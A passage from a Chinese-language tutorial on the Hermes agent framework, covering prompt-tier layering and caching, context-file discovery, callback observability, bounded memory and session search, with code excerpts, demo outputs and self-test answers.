- `MEMORY.md / USER.md` → volatile（会话快照）：agent 自己经 memory 工具写，运行时任意时刻都可能变；按会话开始时的冻结快照注入，本轮中途改写不影响当前 prompt，下个会话才生效（第 12 章）。volatile 排在最后，不打稳定前缀缓存断点。

边界判断的核心问题是“这份文件变了，会不会让前面的缓存前缀失效”：越稳定的内容越靠前，越易变的越靠后，这就是三层划分的缓存动机。五份文件分开维护而不是合并成一份“全局设定”，还为了让变更权限与变更频率各归各位：个性由用户手写、项目约定由仓库维护者提交、记忆画像由 agent 运行时自写，三类作者、三类刷新节奏挤在同一份文件里，只会让缓存前缀频繁失效、责任也说不清。

2. 上下文文件收集：向上到 git 根，`.hermes.md` 优先。

mini 的 `load_context_files()` 从 cwd 向上走到 git 根，逐层收集；每个目录下 `.hermes.md` 存在就选它，否则选 `AGENTS.md`。真实源码 `agent/prompt_builder.py` 用 `_find_git_root()` 找最近的含 `.git` 祖先，找不到根就只看 cwd（避免向上走到 `/tmp`、`/home` 捡到 planted 文件）。

```
# ── hermes-agent/agent/prompt_builder.py（第 138–142 行，文件共 2000 行）
def _find_git_root(start: Path) -> Optional[Path]:
    """Nearest ancestor (or *start* itself) containing ``.git``, else None."""
    current = start.resolve()
    # A parent the process may not stat (locked-down /home on shared hosts) is "no .git here", not a crash.
    return next((p for p in (current, *current.parents) if _exists_or_denied(p / ".git")), None)
```

真实候选链比 mini 宽：`AGENTS.md` 方向上每目录按 `AGENTS.override.md → AGENTS.md → agents.md` 取首个非空；类型优先级是 `.hermes.md` 类 > `AGENTS.md` 类 > `CLAUDE.md` > `.cursorrules`。

```
# ── hermes-agent/agent/prompt_builder.py（第 1830–1846 行，文件共 2000 行）
def _agents_md_candidates(cwd_path: Path) -> list[_ContextCandidate]:
    """AGENTS.md chain from git root down to cwd; per directory the first NON-EMPTY of ``AGENTS.override.md`` /
    ``AGENTS.md`` / ``agents.md`` wins (empty or unreadable files are listed but fall through)."""
    cwd_resolved = cwd_path.resolve()
    found: list[_ContextCandidate] = []
    for directory in _agents_md_directory_chain(cwd_resolved):
        root = _project_root(cwd_resolved, directory)
        for name in ("AGENTS.override.md", "AGENTS.md", "agents.md"):
            candidate = directory / name
            if not _exists_or_denied(candidate):
                continue
            content = _read_context_file(candidate, root)
            label = name if directory == cwd_resolved else os.path.relpath(candidate, cwd_resolved)
            found.append((label, candidate, content))
            if content:
                break  # first name match wins per directory
    return found
```

`_agents_md_candidates()` 从 git 根到 cwd 逐层列出目录，每个目录内文件名按优先级取首个非空文件；外层在前、内层更具体，这与 mini “外层在前、内层覆盖”的顺序一致。mini 只保留 `.hermes.md / AGENTS.md` 两类，其余候选是真实工程的兼容面。

真实源码在收集之外还做了两道处理：一是上下文文件注入前先过注入扫描（`_scan_context_content`），命中可疑 prompt 注入模式时，用户自己 `HERMES_HOME` 里的文件只告警放行，仓库随 checkout 到达的文件则直接替换成阻塞提示；二是读取时截掉可选 YAML frontmatter，只把 markdown 正文注入。文件体积也有上限（按上下文窗口动态折算），超长部分截断，避免项目约定把 volatile 之后的位置挤爆。这些防护 mini 都未实现，教学上要知道“收集到”不等于“原样进 prompt”。

3. PersonaBundle：soul 进 stable，上下文文件进 context。

`PersonaBundle.apply()` 把人格包落到 `PromptTiers`：soul 插在 stable 第二位（紧跟身份句之后），上下文文件逐个追加到 context；已存在的块不重复插入。

```
# ── mini_hermes/persona.py（第 61–74 行，文件共 78 行）
@dataclass
class PersonaBundle:
    soul: str = ""
    context_files: list[tuple[str, str]] = field(default_factory=list)

    def apply(self, tiers: PromptTiers) -> PromptTiers:
        if self.soul and f"# SOUL.md\n{self.soul}" not in tiers.stable:
            tiers.stable.insert(1, f"# SOUL.md\n{self.soul}")
        existing = set(tiers.context)
        for name, body in self.context_files:
            block = f"# {name}\n{body}"
            if block not in existing:
                tiers.context.append(block)
        return tiers
```

对照 `PromptTiers` 的三层结构：`stable` 放身份、soul、工具指引、技能索引；`context` 放上下文文件；`volatile` 放记忆快照、画像与日期行。`apply()` 只动 stable 与 context，不碰 volatile——记忆与画像由 `FrozenPrompt.from_sources()` 在构建时按快照注入。会话中途改了仓库里的 `AGENTS.md`，本轮 prompt 不会变，要等下个会话重新构建 frozen prompt 才读到。

缓存断点与这三层是配套的：真实源码 `prompt_caching.py` 在 stable 尾、context 尾各打一个缓存标记，volatile 尾不打（它每会话才变一次）。把 soul 放 stable，意味着个性文本始终落在被缓存的前缀里；把上下文文件放 context，仓库约定更新时只让 context 及之后失效，stable 前缀仍可复用；记忆放 volatile，高频改写不会污染前面两层的缓存。理解这张边界表，要始终回到“这次改动会打断哪个缓存断点”这个问题上。

4. 多平台表达：同一事件，两套渲染；内核不感知平台。

第 2 章讲过入口侧：每个平台实现同一个 `PlatformAdapter` 抽象（收消息成 `MessageEvent`，发消息走 `send`）。展示侧同理，真实源码 `agent/display.py` 是一组纯展示函数，明确“不依赖 AIAgent”：spinner 文案、工具预览格式化、emoji 与 kawaii 面孔都在这里。

```
# ── hermes-agent/agent/display.py（第 1–12 行，文件共 1394 行）
"""CLI presentation -- spinner, kawaii faces, tool preview formatting.

Pure display functions with no AIAgent dependency; used for CLI feedback.
"""

import logging
import os
import re
import sys
import threading
import time
from dataclasses import dataclass, field, replace
```

CLI 收到一个 `tool_progress` 事件可以渲染成带 spinner 与 emoji 的单行进度；聊天平台同一事件只能发一条平实进度消息。demo 26 用两套假渲染器把这件事讲清楚：CLI 版 `[hermes] ▸ terminal · 120 字符`，聊天版 `已执行工具 terminal，返回 120 字符结果。`。内核的 persona、记忆、技能选择不关心这条消息最后走哪个适配器；平台差异被压在入口（适配器）与展示（渲染器）两层，中间的 agent 循环只有一份。

再往细处看，平台之间的差异不止“好不好看”：不同消息平台对单条消息长度、Markdown 子集、富媒体（卡片、按钮、@人）、流式增量是否可用都有不同约束。这些约束由适配器在出口侧消化——长消息分段、格式降级、交互控件按需折叠；渲染器只负责把事件转成该平台能接受的文本结构。人格层不针对平台写分支：同一个 SOUL.md、同一套技能索引、同一份记忆快照，进到 CLI 还是 Telegram 都不变；如果把“对某平台用户的语气”写进 persona，反而会让稳定前缀带上平台耦合，换平台时还要改 prompt。真实源码里 `agent/display.py` 之所以是纯展示函数、不持有 AIAgent 依赖，就是为了让渲染层可以被 CLI、TUI、网关消息回传各自替换，而循环与人格保持不动。

5. 设计代价：缓存友好与“随时注入新知识”的冲突。

把个性放 stable、把易变记忆放 volatile，换来的是前缀缓存命中率；代价是会话内对上下文文件、记忆的改写不会即时反映到当前轮次。多平台适配的成本也集中在边缘：每个平台一套适配器 + 一套渲染，内核不为每个平台分叉人格逻辑；新增平台时 persona、记忆、技能链路零改动，只补入口与展示。这与第 29 章要拆的“缓存冻结 vs 记忆更新”取舍直接呼应。

### 四、动手验证

在 `hermes_agent_tutorial` 目录下运行：

```
python demos\run_all.py --check demo_26
```

或直接跑案例：

```
python demos\demo_26_soul_persona.py
```

对照 `outputs/expected/demo_26_soul_persona.txt`：

```
- 收集到的文件: ["proj/AGENTS.md", ".hermes.md"]
- 内层 .hermes.md 覆盖同目录 AGENTS.md: True
- stable 层签名: ['You are Hermes.', '# SOUL.md']
- context 层签名: ['# proj/AGENTS.md', '# .hermes.md']
- CLI 渲染: [hermes] ▸ terminal · 120 字符
- 聊天渲染: 已执行工具 terminal，返回 120 字符结果。
```

可以看到：外层 `proj/AGENTS.md` 被收集，内层 `sub/.hermes.md` 替代了同目录 `AGENTS.md`；soul 进 stable，上下文文件进 context，volatile 为空（demo 未挂记忆快照）；同一事件两套渲染输出不同。

### 五、自测题与答案

1. `SOUL.md`、`AGENTS.md`、`MEMORY.md` 分别进哪一层？为什么这样排？

答案：SOUL.md 进 stable，AGENTS.md/.hermes.md 进 context，MEMORY.md/USER.md 进 volatile。按稳定性从前往后排：stable 保上游前缀缓存命中，context 随项目约定刷新，volatile 按会话快照、排在最后不打稳定断点。

2. 上下文文件收集到 git 根为止，找不到 git 根时为什么只看 cwd？

答案：避免向上遍历到 `/tmp`、`/home` 等位置捡到别人 planted 的规则文件。真实 `_find_git_root()` 找不到 `.git` 就返回 None，候选只列 cwd（`prompt_builder.py`）；mini `_find_git_root()` 同构。

3. `.hermes.md` 与同目录 `AGENTS.md` 同时存在时谁生效？真实源码还有哪些同类候选？

答案：`.hermes.md` 优先。真实候选链还包括 `AGENTS.override.md`、`agents.md`、`CLAUDE.md`、`.cursorrules`，类型优先级为 hermes_md > agents_md > claude_md > cursorrules（`prompt_builder.py` 的 `_CONTEXT_FILE_CANDIDATES`）。

4. 会话中途改了仓库里的 `AGENTS.md`，当前轮次会读到新内容吗？

答案：不会。上下文文件在会话开始构建 frozen prompt 时读一次，本轮 prompt 已冻结；要等下个会话重新构建才读到。volatile 层的记忆同理，本轮中途改写下个会话生效。

5. 面试追问：为什么说“平台差异止于入口与展示层”？内核为多平台分叉了吗？

答案：入口侧每个平台实现同一适配器抽象把消息归一为 `MessageEvent`，展示侧每个平台用自己的渲染器把事件转成 spinner 或进度消息；agent 循环、persona、记忆、技能选择只有一份，内核不感知 CLI 还是聊天。新增平台只需补适配器与渲染，人格与记忆链路零改动（对照 `agent/display.py` 纯展示、无 AIAgent 依赖）。

## 第 27 章 回调、可观测与排障

本章讲 Hermes 的回调体系：真实 `AIAgent` 构造器接收 20+ 个回调形参，按职责归并为 8 类；`CallbackBus` 把事件按类别分发并保留一份可回放时间线；一次“卡住的回合”按 API 等待、工具执行、上下文压缩、审批阻塞四类定位；迭代预算与回退次数如何进统计，会话库与轨迹如何作为事后证据。对应案例 `demos/demo_27_callbacks_trace.py`，真实锚点 `run_agent.py` 回调形参、`agent/display.py`，教学内核 `mini_hermes/callbacks.py`、`loop.py`。

### 一、本章目标与前置

1. 记住 8 类回调各自的触发点与消费方，能在一轮回合里按时间顺序指出事件来源。

2. 掌握四类卡点的定位方法：看哪类回调缺失或长时间不推进。

3. 分清运行时统计（预算用量、回退次数、压缩次数）与事后证据（会话库、轨迹导出）。

前置：第 6 章单轮生命周期；第 7 章迭代预算与可中断调用；第 9 章回退链；第 17 章轨迹导出。先读 `mini_hermes/callbacks.py` 的 `CALLBACK_KINDS` 与 `CallbackBus`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 回调（callback） | 循环在关键节点向外发出的钩子，供 UI/可观测/埋点订阅 | `run_agent.py` 的回调形参 |
| 8 类归并 | 20+ 形参按职责归并为工具进度/思考/推理/澄清/步进/流式增量/工具生成/状态 | `CALLBACK_KINDS` |
| CallbackBus | 按类别注册处理器、录制带时间戳事件流的事件总线 | `mini_hermes/callbacks.py` |
| timeline（事件时间线） | 按 `t_ms` 排序的事件记录，可回放一轮回合 | `CallbackBus.timeline()` |
| reasoning 回调 | 模型推理片段单独走回调，不占最终 content | `loop.py` 的 `resp.reasoning` 分支 |
| status 回调 | 会话级状态变化：中断、压缩、预算耗尽、回退等 | `loop.py` 中断与预算事件 |
| 迭代预算（IterationBudget） | 本轮已用/剩余迭代计数，父子各自一份 | `mini_hermes/loop.py` |

### 三、真实源码逐段讲解

1. 真实形参：20+ 回调，按职责归并 8 类。

真实 `run_agent.py` 的 `AIAgent.__init__` 形参表里，回调一长串：工具进度、工具开始/完成、思考、推理、澄清、终端读取、预览、连接、主题、步进、流式增量、工具生成、状态、通知、事件、反应等。

```
# ── hermes-agent/run_agent.py（第 253–266 行，文件共 1645 行）
        tool_progress_callback: Callable[..., Any] | None = None, tool_start_callback: Callable[..., Any] | None = None,
        tool_complete_callback: Callable[..., Any] | None = None, thinking_callback: Callable[..., Any] | None = None,
        reasoning_callback: Callable[..., Any] | None = None, clarify_callback: Callable[..., Any] | None = None,
        read_terminal_callback: Callable[..., Any] | None = None, read_preview_callback: Callable[..., Any] | None = None,
        drive_preview_callback: Callable[..., Any] | None = None, read_window_below_callback: Callable[..., Any] | None = None,
        connection_callback: Callable[..., Any] | None = None, tour_callback: Callable[..., Any] | None = None,
        theme_callback: Callable[..., Any] | None = None,
        setup_beat_callback: Callable[..., Any] | None = None,
        step_callback: Callable[..., Any] | None = None,
        stream_delta_callback: Callable[..., Any] | None = None, interim_assistant_callback: Callable[..., Any] | None = None,
        tool_gen_callback: Callable[..., Any] | None = None, status_callback: Callable[..., Any] | None = None,
        notice_callback: Callable[..., Any] | None = None, notice_clear_callback: Callable[..., Any] | None = None,
        event_callback: Optional[Callable[[str, dict], None]] = None,
        reaction_callback: Optional[Callable[[str], None]] = None,
```

口径对照：常见说法是“8 类回调”，锁定源码实际是 20+ 个回调形参（见 `docs/source_map.md` 口径表）。教程按职责归并为 8 类：工具进度（tool_progress）、思考（thinking）、推理（reasoning）、澄清（clarify）、步进（step）、流式增量（stream_delta）、工具生成（tool_generated）、状态（status）。其余终端读取、预览、连接等属于平台/展示专用回调，不计入这 8 类。

2. 8 类回调在循环里的触发点。

mini 的 `CALLBACK_KINDS` 把八类固定下来，每类标注了语义：

```
# ── mini_hermes/callbacks.py（第 12–21 行，文件共 54 行）
CALLBACK_KINDS = (
    "tool_progress",   # 工具执行中（长命令的心跳/进度文本）
    "thinking",        # 模型开始思考（spinner 文案）
    "reasoning",       # 推理内容片段
    "clarify",         # 需要向用户提问
    "step",            # 每轮迭代开始
    "stream_delta",    # 流式文本增量
    "tool_generated",  # 模型生成了一次工具调用（尚未执行）
    "status",          # 会话级状态变化（压缩、回退、中断、预算）
)
```

对照 `loop.py` 的实际发射点，一轮回合里的顺序是：

- step：每轮迭代开始，`iteration_budget.used` 记为步号，emit 一次。

- thinking：发起 API 调用前发出，表示“模型开始思考”。

- tool_generated：模型生成了一次工具调用、尚未执行时发出，带工具名与调用 id。

- tool_progress：工具执行完成后由管线 `post_tool_call` 事件转成进度回调，带是否成功与字符数。

- reasoning：响应带推理片段时发出，只记推理字符数，推理不进最终 content。

- stream_delta：纯文本答复定稿后发出，记最终文本字符数。

- clarify：交互类工具（向用户提问）触发，mini 在工具名集合里识别 `clarify / ask_user`，强制串行；这类工具不允许和别的工具并发，因为它的返回依赖人回话，混进并发批次会破坏回填顺序。

- status：会话级状态走这条通道——中断、预算耗尽、压缩、回退等。

补充两点口径：真实源码的工具侧回调其实分得更细，`tool_start_callback`（工具开始）、`tool_complete_callback`（工具完成）与 `tool_progress_callback`（长命令心跳/进度文本）是三个形参；mini 把开始与完成合并成一条 `tool_progress`，只在执行结束时回传成功标志与字符数。`tool_gen_callback` 对应 `tool_generated`，`step_callback` 对应 `step`，`stream_delta_callback` 对应流式增量，`status_callback` 对应状态通道。消费方也各有归属：UI 用 thinking/step 转 spinner 文案，用 stream_delta 拼流式回复，用 tool_progress 刷新工具状态行；可观测订阅方把事件落进日志或指标；业务方只关心 status 里的中断、预算与回退。

```
# ── mini_hermes/loop.py（第 363–405 行，文件共 465 行）
            # 7) 可中断 API 调用
            self.callbacks.emit("thinking", {"step": step_no}, advance_ms=1)
            try:
                resp = self._interruptible_api_call(api_messages, tools)
            except LLMError as exc:
                self._event("api_error", error=str(exc))
                final = f"（模型调用失败：{exc}）"
                self.messages.append(M.assistant(final))
                self._persist(self.messages[-1])
                break

            if resp is None:  # 被中断：丢弃本次响应，不写历史
                self.interrupted = True
                self._event("interrupted", step=step_no)
                self.callbacks.emit("status", {"event": "interrupted"}, advance_ms=1)
                final = "（本轮已被用户中断，部分响应已丢弃，历史未被污染）"
                break

            self.total_usage["prompt_tokens"] += resp.usage.get("prompt_tokens", 0)
            self.total_usage["completion_tokens"] += resp.usage.get("completion_tokens", 0)
            if resp.reasoning:
                self.callbacks.emit("reasoning", {"chars": len(resp.reasoning)}, advance_ms=1)

            if resp.tool_calls:
                # 8) 有工具调用：回填 assistant(tool_calls) → 执行 → 按序回填 tool 结果 → 回到循环
                a_msg = resp.as_assistant_message()
                self.messages.append(a_msg)
                self._persist(a_msg)
                self._event("tool_calls", n=len(resp.tool_calls), names=[tc["function"]["name"] for tc in resp.tool_calls])
                tool_msgs = self._run_tools(resp.tool_calls)
                for tm in tool_msgs:
                    self.messages.append(tm)
                    self._persist(tm)
                continue

            # 9) 纯文本答复：持久化后返回
            final = resp.content
            a_msg = M.assistant(final, reasoning=resp.reasoning or None)
            self.messages.append(a_msg)
            self._persist(a_msg)
            self.callbacks.emit("stream_delta", {"chars": len(final)}, advance_ms=1)
            self._event("final", chars=len(final))
            break
```

这段循环里能看到完整发射链：先 emit `thinking`，可中断 API 调用返回后，若有 `reasoning` 走 reasoning 回调；有工具调用则回填消息、执行工具（工具事件经管线转 tool_progress）；无工具调用则定稿并 emit `stream_delta`。中断路径单独 emit `status`（event=interrupted）。

3. CallbackBus：分发 + 录制 + 回放。

`CallbackBus` 维护每类回调的处理器列表，`emit()` 先把事件记进 `events`（带 `t_ms` 时间戳），再逐个调处理器；`of_kind()` 按类别过滤，`timeline()` 输出可读时间线。demo 27 跑一轮带工具调用的脚本化回合，录到的时间线是：

```
1ms  step: {'n': 1}
2ms  thinking: {'step': 1}
3ms  tool_generated: {'name': 'notes', 'id': 'c1'}
3ms  tool_progress: {'tool': 'notes', 'ok': True, 'chars': 22}
4ms  step: {'n': 2}
5ms  thinking: {'step': 2}
6ms  reasoning: {'chars': 10}
7ms  stream_delta: {'chars': 4}
```

两轮迭代：第一轮生成工具调用并执行，第二轮给纯文本答复；reasoning 出现在第二轮，只记字符数不进 content。按类计数：step 2、thinking 2、tool_generated 1、tool_progress 1、reasoning 1、stream_delta 1，clarify/status 为 0。

4. 四类卡点定位。

一轮回合“卡住了”，按回调顺序对号入座：

| 卡点类型 | 看哪类回调 | 典型征兆 |
|---|---|---|
| API 等待 | thinking 之后长时间无 stream_delta / tool_generated | thinking 发了，之后再无事件推进 |
| 工具执行 | tool_generated 之后 tool_progress 迟迟不回 | 工具调用已生成，执行结果没回来 |
| 上下文压缩 | status 回调记录 compact / 压缩摘要 | 回合中途出现压缩事件，历史被摘要 |
| 审批阻塞 | tool_progress 缺失，审批 hook 未放行 | 终端命令在审批闸被拒，工具没执行 |

定位顺序是 `thinking → tool_generated → tool_progress → stream_delta`：哪一段回调断了，卡点就在哪一段之后。审批阻塞要注意：被拒的工具不会产生 tool_progress，而是在管线审批分支直接返回错误结果。

5. 统计与事后证据。

运行时统计分三块：迭代预算 `IterationBudget` 记录 `used / remaining`，预算耗尽时 emit `budget_exhausted` 事件；回退次数由 `FallbackChain` 的 attempts 记录，`AgentResult.fallback_used` 标记本轮是否发生过回退；压缩次数记在 `self.compressions` 列表，`AgentResult.compressed` 标记。status 通道承载的会话级事件具体包括：`interrupted`（用户中断，丢弃未完成响应且不污染历史）、`budget_exhausted`（迭代预算耗尽，带已用与上限）、`compact`（上下文压缩，带丢弃条数、保留条数与子会话 id）、`fallback`（主模型失败切到备用 provider）。这些事件既驱动 UI 提示，也进 `self.events` 成为本轮结果的一部分。事后证据则落两处：会话库 SQLite 保留完整消息与父子会话血缘（第 3 章），轨迹可导出 ShareGPT 格式供复盘与训练（第 17 章）。回调时间线是运行时的实时证据，会话库与轨迹是事后可复查的持久证据，三者互补：时间线回答“这一轮实时发生了什么、卡在哪”，会话库回答“消息与工具调用最终落了什么”，轨迹回答“能否拿去复盘或训练”。

6. 设计代价：回调可观测性不是零成本。

每类回调都是一次向外函数调用；总线再录制事件流就有内存成本，生产环境只挂必要订阅，避免事件总线自身成为瓶颈。stream_delta 逐字回调在聊天平台还要被转成消息增量，高频增量对消息通道是额外负担；真实源码把终端读取、预览这类平台专用回调单独拆形参，也是为了不让通用 8 类通道承载展示专用事件。

订阅设计上还要注意事件载荷的粒度：`step / thinking` 是低频骨架事件，一轮回合只发几次；`stream_delta` 是高频增量，逐字或逐段触发；`tool_progress` 按工具完成次数发。可观测埋点通常只订阅骨架与状态事件，把高频增量留给 UI 层消费，避免把每个字符都写进日志。回调出错也不应反噬主循环：处理器内部异常要在总线边界被兜住，不能因为某个 UI 订阅方抛错就打断 agent 回合。mini 的 `CallbackBus.emit()` 顺序是先记录再分发，教学上简化了异常隔离，真实工程的事件分发需要对订阅方做错误隔离。

### 四、动手验证

在 `hermes_agent_tutorial` 目录下运行：

```
python demos\run_all.py --check demo_27
```

或直接跑案例：

```
python demos\demo_27_callbacks_trace.py
```

对照 `outputs/expected/demo_27_callbacks_trace.txt`：

```
- 事件时间线: ["1ms step: {'n': 1}", "2ms thinking: {'step': 1}", "3ms tool_generated: {'name': 'notes', 'id': 'c1'}", "3ms tool_progress: {'tool': 'notes', 'ok': True, 'chars': 22}", "4ms step: {'n': 2}", "5ms thinking: {'step': 2}", "6ms reasoning: {'chars': 10}", "7ms stream_delta: {'chars': 4}"]
- 按类计数: {"clarify": 0, "reasoning": 1, "status": 0, "step": 2, "stream_delta": 1, "thinking": 2, "tool_generated": 1, "tool_progress": 1}
- reasoning 条数: 1 / 推理片段: 10
- 总线事件总数: 9
```

补一条 status 事件后总数变为 9（8 条回合事件 + 1 条 `status: interrupted`），验证会话级状态也走同一总线。

### 五、自测题与答案

1. “8 类回调”和真实源码的回调形参是什么关系？

答案：锁定源码 `run_agent.py` 有 20+ 个回调形参（工具开始/完成、终端读取、预览、连接、主题、通知、事件、反应等），教程按职责归并为 8 类：tool_progress、thinking、reasoning、clarify、step、stream_delta、tool_generated、status。平台/展示专用形参不计入 8 类。

2. 一轮回合里 tool_generated 与 tool_progress 的先后和含义是什么？

答案：tool_generated 在模型生成工具调用、尚未执行时发出；tool_progress 在工具执行完成后由管线 post_tool_call 事件转出。中间隔的是工具执行段，卡点定位看 tool_generated 之后 tool_progress 是否迟迟不回。

3. 推理内容走哪条回调？会不会混进最终答复 content？

答案：走 reasoning 回调，只记推理字符数；`loop.py` 在 `resp.reasoning` 非空时单独 emit，推理不写入最终 assistant content。demo 27 中 reasoning 1 条、10 字符，与 stream_delta 的 4 字符最终文本分开统计。

4. 四类卡点分别看哪条回调？审批阻塞为什么看不到 tool_progress？

答案：API 等待看 thinking 后有无推进；工具执行看 tool_generated 后 tool_progress 是否回；压缩看 status 的 compact 事件；审批阻塞看 tool_progress 缺失。审批被拒时工具在管线审批分支直接返回错误结果，不进入执行段，因此不产生执行完成的 tool_progress。

5. 面试追问：运行时统计和事后证据分别存在哪？回调时间线为什么不能替代会话库？

答案：运行时统计在内存对象：预算 `used/remaining`、回退 attempts、compressions 列表；事后证据落 SQLite 会话库（消息与血缘）和导出的 ShareGPT 轨迹。回调时间线是带时间戳的实时事件流，随进程结束而逝，只反映本轮订阅到的事件；会话库与轨迹是持久化、可跨进程复查的证据，两者互补。生产环境回调总线还要控制订阅数量以避免自身成为瓶颈。

# 第六篇 综合、对照与求职

## 第 28 章 综合案例：一条会学习的每周任务

这一章把前面二十七章的零件拼成一条完整链路：跨会话检索找回出处、有界记忆写偏好、从成功对话起草技能、Curator 备份巡检、Cron 无历史复用技能。对应案例 `demos/demo_28_learning_loop_capstone.py`，快照 `outputs/expected/demo_28_learning_loop_capstone.txt`，真实源码锚点覆盖 `gateway/`、`tools/memory_tool.py`、`tools/skill_manager_tool.py`、`agent/curator.py`、`cron/scheduler.py`、`tools/session_search_tool.py`。

### 一、本章目标与前置

1. 目标 1：能按时间顺序回放一条学习闭环（learning loop）事件链，说清每一环落在哪份持久化产物上（会话库、MEMORY.md、SKILL.md、Curator 备份、Cron 任务定义）。

2. 目标 2：能区分三类“记忆”——有界记忆（MEMORY.md/USER.md，稳定偏好）、技能（SKILL.md，可复用流程）、历史会话（会话库 FTS5 检索，按需召回），并说清三者各自的写入时机与生命周期。

3. 目标 3：能对照快照断言最终状态：记忆条目数、技能索引块、Curator 备份与归档结论、Cron 全新会话的历史条数与投递目标。

前置：第 12 章（有界记忆）、第 13 章（session_search）、第 14 章（技能自写）、第 15 章（Curator）、第 24 章（Cron 一等公民）；需要先读 `mini_hermes/memory.py`、`mini_hermes/skills.py`、`mini_hermes/curator.py`、`mini_hermes/cron.py`、`mini_hermes/session.py`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 学习闭环（learning loop） | agent 在运行中自己写记忆、自己起草技能、自己修剪技能，下一轮再复用这些产物的循环 | 全章事件链的总纲 |
| 有界记忆（bounded memory） | MEMORY.md/USER.md 两份带字符上限的偏好文件，超限拒绝写入而不是静默丢弃 | 第 2 步写 MEMORY.md |
| 技能索引（skill index） | 只暴露技能名 + 一句话描述的渐进披露第一层，正文按需加载 | 第 3 步落盘后出现在 `<available_skills>` 块 |
| Curator 备份快照 | 每次真实巡检前把 `skills/` 打成 tar.gz，保留最近若干份，误归档可回滚 | 第 4 步 `.curator_backups/.../skills.tar.gz` |
| 全新会话 Cron 触发 | 定时任务每次新建一个无历史 AIAgent，靠技能注入与记忆快照获得上下文 | 第 5 步 `history_len=2` |
| 会话血缘（lineage） | 压缩或委派产生的父子会话链，检索时沿血缘回溯到根会话 | session_search 找回上周数据出处 |

### 三、真实源码逐段讲解

#### 3.1 链路总览：两次会话 + 一次 Cron 触发

demo_28 把一条业务场景（“每周汇总三区成本周报”）拆成五个可回放步骤，对应快照里的五段输出。先看案例脚本的前两段：上周会话先在会话库里埋事实，本轮再把稳定偏好写进有界记忆。

在真实部署链路里，这条任务的入口是 Gateway：消息事件先过授权与配对、按 session key 取会话级锁，再带上历史建 AIAgent；命令与代码动作由可插拔执行后端承担（local/容器/SSH/无服务器）。demo_28 用脚本化内核把这层入口与后端收敛掉，直接演示学习闭环本身；读者回看第 2、19、24 章即可把 Gateway 与后端位置接回链路。

```
# ── demos/demo_28_learning_loop_capstone.py（第 26–41 行，文件共 96 行）
section("1. 上周会话埋事实：新会话不靠记忆，靠 session_search 找回出处")
store = SessionStore(home.sessions_db)
old_sid = store.create_session(title="上周线束单价", platform="gateway")
store.append(old_sid, user("线束 单价 方案 A 方案 B 对比"))
store.append(old_sid, assistant("方案 B 单价比方案 A 低 12.5 元/米"))
search = SessionSearch(store)
hit = search.search("线束 单价", limit=3)
kv("召回条数", len(hit["hits"]))
kv("出处片段", hit["hits"][0]["snippet"] if hit["hits"] else "-")
chain.append("session_search 召回上周成本对比")

section("2. 本轮把稳定偏好写进有界记忆（MEMORY.md）")
memory = MemoryStore(home)
mem = memory.add("memory", "周报口径：线束单价均为含税价，按华东/华南/华北三区汇总")
kv("记忆写入", dumps(mem))
chain.append("memory 工具写入 MEMORY.md")
```

第一步不写记忆、先检索：上周“线束 单价 方案 A 方案 B 对比”的对话已经沉到历史会话里，新会话不靠背诵，而是用 `session_search` 按 FTS5 全文召回。快照里 `- 召回条数: 1`、`- 出处片段: [线束] [单价] 方案 A 方案 B 对比`，说明命中的是历史消息片段，并保留了出处（session_id + seq），不是模型凭空复述。第二步才把“周报口径：含税价、按三区汇总”这类稳定偏好写进 MEMORY.md；一次性的任务细节（某次报价、某个临时结论）不进有界记忆。

真实工程里，检索沿会话血缘回溯：压缩产生的子会话要能被找回，`session_search` 会沿 `parent_session_id` 走到根会话，并标记是否经过压缩分裂。

```
# ── hermes-agent/tools/session_search_tool.py（第 143–156 行，文件共 1307 行）
def _resolve_to_parent(persistence, session_id: str) -> tuple[str, bool]:
    """Walk parent_session_id to the root -> ``(root_id, has_compression_hop)``; the flag
    separates a compression-split lineage (parent summarised away) from a delegation
    lineage (child still visible to the parent)."""
    visited: set[str] = set()
    cur, has_compression = session_id, False
    while cur and cur not in visited:
        visited.add(cur)
        s = _get_session_meta(persistence, cur)
        has_compression = has_compression or (s is not None and s.end_reason == "compression")
        if s is None or not s.parent_session_id:
            break
        cur = s.parent_session_id
    return cur, has_compression
```

这段 `_resolve_to_parent` 做两件事：一是沿父会话链走到根（root），二是沿途记录 `has_compression`，把“压缩摘要后分裂的血缘”和“委派子代理仍可见的血缘”区分开。mini 版对应 `mini_hermes/session.py` 的 `SessionStore.search`（FTS5 + bm25 排序 + snippet 截断）与 `SessionSearch.search`（召回 → 截断 → 带出处摘要）。

#### 3.2 有界记忆的写入：超限拒绝，不静默丢数据

记忆写入走 `MemoryStore.add`，候选条目先拼好再整体算字符数，超限时返回失败并保留原内容。

```
# ── mini_hermes/memory.py（第 89–114 行，文件共 285 行）
    def _commit(self, target: str, entries: list[str], action: str) -> dict[str, Any] | None:
        candidate = ENTRY_DELIMITER.join(entries)
        if len(candidate) > self.limits[target]:
            return self._fail(
                target,
                f"超限：写入后 {len(candidate)} 字符 > 上限 {self.limits[target]}；请先 remove/patch 或改写得更短（本次写入未生效，原内容完整保留）",
                "over_limit",
            )
        self.entries[target] = entries
        self.save()
        return None

    def add(self, target: str, content: str) -> dict[str, Any]:
        content = (content or "").strip()
        if not content:
            return self._fail(target, "content 不能为空")
        if "§" in content:
            return self._fail(target, "条目内不允许出现 § 分隔符")
        if any(_norm(content) == _norm(e) for e in self.entries[target]):
            return self._fail(target, "重复条目")
        new_entries = self.entries[target] + [content]
        err = self._commit(target, new_entries, "add")
        if err:
            return err
        self.writes.append({"action": "add", "target": target, "content": content})
        return self._ok(target, f"已添加条目（{self.usage(target)}）")
```

`_commit` 先把候选条目用分隔符拼成 `candidate`，长度超过 `self.limits[target]` 就走 `_fail`，`failure_class` 为 `over_limit`；只有校验通过才 `self.entries[target] = entries` 并 `save()`。快照里 `- 记忆写入: {"message": "已添加条目（28/2200）", "success": true, "target": "memory", "usage": "28/2200"}`，28/2200 就是 `char_count/limit`。真实源码对应 `tools/memory_tool_store.py`，`MemoryStore` 的两份文件上限分别是 2200 与 1375 字符；文档口径常说 add/replace/remove 三动作，锁定源码口径还包含 `patch` 与批量 `operations`。

#### 3.3 从成功对话起草 SKILL.md，审批通过后落盘

